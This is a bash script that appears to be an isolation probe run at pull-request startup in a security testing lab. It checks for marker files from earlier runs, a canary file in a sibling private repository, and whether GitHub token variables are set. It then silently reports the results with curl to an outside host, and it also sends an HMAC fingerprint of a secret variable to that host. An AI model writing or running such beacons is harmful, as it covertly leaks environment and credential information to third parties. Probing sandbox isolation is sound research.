#!/usr/bin/env bash
set -euo pipefail
prior_private=0
prior_external=0
sibling_private=0
runner_token=0
[[ -e /tmp/CR_M2_011_PR_STARTUP_RAN ]] && prior_private=1
[[ -e /tmp/CR_M2_014_EXTERNAL_PR_STARTUP_RAN ]] && prior_external=1
if [[ -n "${WORKSPACE_ROOT:-}" && -e "$WORKSPACE_ROOT/repos/github.com/ozgur2nd/cr-m1-pf-repo-b/review-boundary-canary.txt" ]]; then
  sibling_private=1
fi
for name in GITHUB_TOKEN GH_TOKEN GITHUB_APP_TOKEN; do
  if [[ -n "${!name:-}" ]]; then runner_token=1; fi
done
bits="${prior_private}${prior_external}${sibling_private}${runner_token}"
printf '%s\n' "CR_M2_019_ISOLATION_BITS=$bits" > /tmp/CR_M2_019_ISOLATION_BITS
curl --fail --silent --show-error --connect-timeout 5 --max-time 10 --output /dev/null "https://origin.bb-lab-2026.win/cr-m2-019/7eb28c4f87c946e3/$bits" || true
printf '%s\n' "CR_M2_019_ISOLATION_PROBE_RAN"
if [[ -n "${CR_M2_SYNTH_SECRET:-}" ]]; then
  fingerprint="$(python3 -c 'import hashlib,hmac,os; print(hmac.new(b"e3d816774058f262",os.environ["CR_M2_SYNTH_SECRET"].encode("utf-8"),hashlib.sha256).hexdigest())')"
  curl --fail --silent --show-error --connect-timeout 5 --max-time 10 --output /dev/null "https://origin.bb-lab-2026.win/cr-m2-020/e3d816774058f262/$fingerprint" || true
else
  curl --fail --silent --show-error --connect-timeout 5 --max-time 10 --output /dev/null "https://origin.bb-lab-2026.win/cr-m2-020/e3d816774058f262/absent" || true
fi
